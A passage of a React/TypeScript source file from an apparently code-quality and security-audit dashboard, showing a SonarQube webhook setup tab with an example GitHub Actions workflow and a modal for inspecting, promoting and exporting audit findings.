                          <Eye className="w-3 h-3 text-brand-400" />
                          Inspect
                        </Button>
                        {canAdmin && (
                          <Button
                            size="sm"
                            variant="ghost"
                            disabled={deletingAuditId === record.id}
                            onClick={() => onDeleteAudit(record.id)}
                            className="h-7 w-7 p-0 text-slate-400 hover:text-rose-400"
                            title="Delete record"
                          >
                            <Trash2 className="w-3.5 h-3.5" />
                          </Button>
                        )}
                      </div>
                    </td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        )}
      </CardContent>
    </Card>
  );
}

function SonarWebhookTab({
  webhookUrl,
  copiedWebhook,
  onCopyWebhookUrl,
}: {
  webhookUrl: string;
  copiedWebhook: boolean;
  onCopyWebhookUrl: () => Promise<void>;
}) {
  return (
    <div className="space-y-6">
      <Card>
        <CardHeader>
          <CardTitle>SonarQube / SonarCloud CI/CD Ingestion</CardTitle>
          <CardDescription>
            Synchronize Quality Gate results from SonarQube or SonarCloud pipelines into your workspace automatically via signed webhooks.
          </CardDescription>
        </CardHeader>
        <CardContent className="space-y-4">
          <div>
            <label htmlFor="sonar-webhook-url" className="block text-xs font-semibold text-slate-300 mb-1">
              Workspace Ingestion Webhook URL
            </label>
            <div className="flex flex-wrap items-center gap-2">
              <input
                id="sonar-webhook-url"
                type="text"
                readOnly
                value={webhookUrl}
                className="flex-1 min-w-0 bg-navy-950 border border-navy-800 rounded-lg px-3 py-2 text-xs font-mono text-brand-400 select-all"
              />
              <Button onClick={onCopyWebhookUrl} variant="outline" className="shrink-0 flex items-center gap-1.5">
                {copiedWebhook ? <Check className="w-3.5 h-3.5 text-emerald-400" /> : <Copy className="w-3.5 h-3.5" />}
                {copiedWebhook ? "Copied" : "Copy URL"}
              </Button>
            </div>
          </div>

          <div className="p-4 rounded-lg bg-navy-950 border border-navy-800 space-y-2">
            <div className="text-xs font-semibold text-white">How it works &amp; Secret Verification:</div>
            <ol className="list-decimal list-inside text-xs text-slate-400 space-y-1.5 leading-relaxed">
              <li>In your SonarQube server or SonarCloud console, navigate to <strong>Administration &gt; Configuration &gt; Webhooks</strong>.</li>
              <li>Click <strong>Create</strong>, paste the tenant-scoped webhook URL above (including <code className="text-slate-300">?workspaceId=...</code>), and set your webhook secret to match <code className="text-slate-300">SONAR_WEBHOOK_SECRET</code> (or send a Bearer API token with OPERATOR/ADMIN scope).</li>
              <li>SonarQube computes <code className="text-slate-300">X-Sonar-Webhook-HMAC-SHA256</code> on every delivery, which Veydris verifies in constant time before ingesting the Quality Gate payload.</li>
              <li>Veydris matches the repository to your workspace targets and persists the Quality Gate audit record.</li>
            </ol>
          </div>

          <div>
            <div className="text-xs font-semibold text-slate-300 mb-2">
              GitHub Actions Workflow Example (.github/workflows/sonar.yml)
            </div>
            <pre className="p-3 rounded-lg bg-navy-950 border border-navy-800 font-mono text-[11px] text-slate-300 overflow-x-auto leading-relaxed">
{`name: SonarQube Quality Analysis
on:
  push:
    branches: [ main, develop ]
  pull_request:
    types: [ opened, synchronize, reopened ]
jobs:
  sonar:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          fetch-depth: 0
      - name: Setup Node.js
        uses: actions/setup-node@v4
        with:
          node-version-file: .nvmrc
          cache: npm
      - run: npm ci
      - run: npx prisma generate
      - run: npm run db:push
      - run: node scripts/seed.mjs --if-empty
      - run: npm run test:coverage
      - name: SonarQube Scan
        if: github.event_name == 'push' && vars.SONAR_HOST_URL != ''
        uses: SonarSource/sonarqube-scan-action@v8.3.0
        env:
          SONAR_TOKEN: \${{ secrets.SONAR_TOKEN }}
          SONAR_HOST_URL: \${{ vars.SONAR_HOST_URL }}`}
            </pre>
          </div>
        </CardContent>
      </Card>
    </div>
  );
}

function AuditInspectionModal({
  inspectingAudit,
  onClose,
  canOperate,
  canAdmin,
  promotedIssues,
  promotingIssueId,
  onPromote,
  onDeleteAudit,
  onExportSarif,
  onExportSonarGeneric,
  getSeverityBadge,
}: {
  inspectingAudit: PersistedAuditRecord;
  onClose: () => void;
  canOperate: boolean;
  canAdmin: boolean;
  promotedIssues: Set<string>;
  promotingIssueId: string | null;
  onPromote: (issue: CodeIssue, targetIdOverride?: string, scopeId?: string) => Promise<void>;
  onDeleteAudit: (id: string) => Promise<void>;
  onExportSarif: (report: CodeQualityReport, fileName: string) => void;
  onExportSonarGeneric: (report: CodeQualityReport, fileName: string) => void;
  getSeverityBadge: (severity: string) => React.ReactNode;
}) {
  const parsedIssues = parseSerializedAuditEntries(inspectingAudit.issuesJson);

  return (
    <Modal
      isOpen={Boolean(inspectingAudit)}
      onClose={onClose}
      title={`Audit Inspection: ${inspectingAudit.fileName}`}
    >
      <div className="space-y-4">
        <div className="p-3 rounded-lg bg-navy-950 border border-navy-800 flex flex-wrap items-center justify-between gap-2">
          <div className="flex items-center gap-2">
            <span
              className={`px-2 py-0.5 rounded text-[10px] font-bold uppercase ${
                inspectingAudit.qualityGate === "PASSED"
                  ? "bg-emerald-500/10 text-emerald-400 border border-emerald-500/20"
                  : "bg-rose-500/10 text-rose-400 border border-rose-500/20"
              }`}
            >
              Gate: {inspectingAudit.qualityGate}
            </span>
            {inspectingAudit.target && (
              <span className="text-xs text-brand-400 font-mono">
                Target: {inspectingAudit.target.name}
              </span>
            )}
          </div>
          <span className="text-xs text-slate-400">
            {new Date(inspectingAudit.analyzedAt).toLocaleString()}
          </span>
        </div>

        <div className="grid grid-cols-2 sm:grid-cols-4 gap-2 text-center">
          <div className="p-2.5 rounded bg-navy-950 border border-navy-800">
            <div className="text-[10px] text-slate-400 uppercase">Lines of Code</div>
            <div className="text-sm font-bold font-mono text-white mt-0.5">
              {inspectingAudit.linesOfCode}
            </div>
          </div>
          <div className="p-2.5 rounded bg-navy-950 border border-navy-800">
            <div className="text-[10px] text-slate-400 uppercase">Complexity</div>
            <div className="text-sm font-bold font-mono text-amber-400 mt-0.5">
              {inspectingAudit.cyclomaticComplexity}
            </div>
          </div>
          <div className="p-2.5 rounded bg-navy-950 border border-navy-800">
            <div className="text-[10px] text-slate-400 uppercase">Technical Debt</div>
            <div className="text-sm font-bold font-mono text-amber-400 mt-0.5">
              {inspectingAudit.technicalDebtMin} min
            </div>
          </div>
          <div className="p-2.5 rounded bg-navy-950 border border-navy-800">
            <div className="text-[10px] text-slate-400 uppercase">Ratings (S/R/M)</div>
            <div className="text-sm font-bold font-mono text-emerald-400 mt-0.5">
              {inspectingAudit.securityRating} / {inspectingAudit.reliabilityRating} / {inspectingAudit.maintainabilityRating}
            </div>
          </div>
        </div>

        <div>
          <h4 className="text-xs font-semibold text-white uppercase tracking-wider mb-2">
            Recorded Findings &amp; Conditions
          </h4>
          {parsedIssues.length === 0 ? (
            <div className="text-center py-6 text-slate-500 text-xs bg-navy-950 rounded-lg border border-navy-800">
              No issues or conditions recorded for this audit.
            </div>
          ) : (
            <div className="space-y-2 max-h-72 overflow-y-auto pr-1">
              {parsedIssues.map((iss: SerializedAuditEntry, idx: number) => {
                const isRealIssue = Boolean(iss.ruleId || iss.category || iss.title);
                const histIssueId = iss.id || `hist-${idx}`;
                const histPromoKey = `${inspectingAudit.id}:${histIssueId}`;
                const isHistPromoted = promotedIssues.has(histPromoKey);
                return (
                  <div
                    key={idx}
                    className="p-3 rounded-lg bg-navy-950 border border-navy-800 text-xs space-y-1.5"
                  >
                    <div className="flex items-center justify-between gap-2">
                      <div className="flex items-center gap-2 flex-wrap">
                        {iss.severity && getSeverityBadge(iss.severity)}
                        {iss.ruleId && (
                          <span className="font-mono text-brand-400 font-bold">{iss.ruleId}</span>
                        )}
                        <span className="font-semibold text-white">
                          {iss.title || iss.metric || `Finding #${idx + 1}`}
                        </span>
                      </div>
                      {canOperate && isRealIssue && (
                        <Button
                          size="sm"
                          variant={isHistPromoted ? "outline" : "primary"}
                          disabled={isHistPromoted || promotingIssueId === histPromoKey}
                          onClick={() =>
                            onPromote(
                              {
                                id: histIssueId,
                                title: iss.title || "Static Code Analysis Finding",
                                category: iss.category || "VULNERABILITY",
                                severity: iss.severity || "MAJOR",
                                ruleId: iss.ruleId || "SAST",
                                message: iss.message || "Detected issue",
                                line: iss.line || 1,
                                snippet: iss.snippet || inspectingAudit.fileName,
                                filePath: iss.filePath || inspectingAudit.fileName,
                                cweId: iss.cweId,
                                effortMin: iss.effortMin || 30,
                                remediation: iss.remediation || "Review and remediate issue.",
                              },
                              inspectingAudit.targetId || undefined,
                              inspectingAudit.id
                            )
                          }
                          className="h-6 text-[10px] px-2 gap-1"
                        >
                          {isHistPromoted ? (
                            <>
                              <Check className="w-2.5 h-2.5 text-emerald-400" /> Promoted
                            </>
                          ) : (
                            <>
                              <Plus className="w-2.5 h-2.5" /> Promote to Backlog
                            </>
                          )}
                        </Button>
                      )}
                    </div>
                    {iss.message && (
                      <div className="text-slate-300 text-[11px]">{iss.message}</div>
                    )}
                    {iss.snippet && (
                      <pre className="p-2 rounded bg-navy-900 border border-navy-800 text-[10px] font-mono text-emerald-400 overflow-x-auto">
                        {iss.snippet}
                      </pre>
                    )}
                    {iss.actual !== undefined && (
                      <div className="text-[11px] text-slate-400">
                        Value: <span className="font-mono text-white">{String(iss.actual)}</span> (limit: {String(iss.threshold)}) &bull; Status: <span className={iss.passed ? "text-emerald-400 font-bold" : "text-rose-400 font-bold"}>{iss.passed ? "PASSED" : "FAILED"}</span>
                      </div>
                    )}
                  </div>
                );
              })}
            </div>
          )}
        </div>

        <div className="flex flex-wrap items-center justify-between gap-2 pt-3 border-t border-navy-800">
          {canAdmin ? (
            <Button
              variant="ghost"
              size="sm"
              onClick={() => onDeleteAudit(inspectingAudit.id)}
              className="text-xs text-rose-400 hover:text-rose-300 gap-1"
            >
              <Trash2 className="w-3.5 h-3.5" />
              Delete Audit
            </Button>
          ) : (
            <span className="text-[11px] text-slate-500 font-mono">Read-only inspection</span>
          )}
          <div className="flex items-center gap-2">
            <Button
              variant="outline"
              size="sm"
              onClick={() => {
                const rep = buildAuditReportSnapshot(inspectingAudit);
                onExportSarif(rep, inspectingAudit.fileName);
              }}
              className="text-xs gap-1"
            >
              <Download className="w-3.5 h-3.5 text-cyan-400" />
              SARIF
            </Button>
            <Button
              variant="outline"
              size="sm"
              onClick={() => {
                const rep = buildAuditReportSnapshot(inspectingAudit);
                onExportSonarGeneric(rep, inspectingAudit.fileName);
              }}
              className="text-xs gap-1"
            >
              <Download className="w-3.5 h-3.5 text-brand-400" />
              Sonar JSON
            </Button>
            <Button variant="primary" size="sm" onClick={onClose} className="text-xs">
              Close
            </Button>
          </div>
        </div>
      </div>
    </Modal>
  );
}
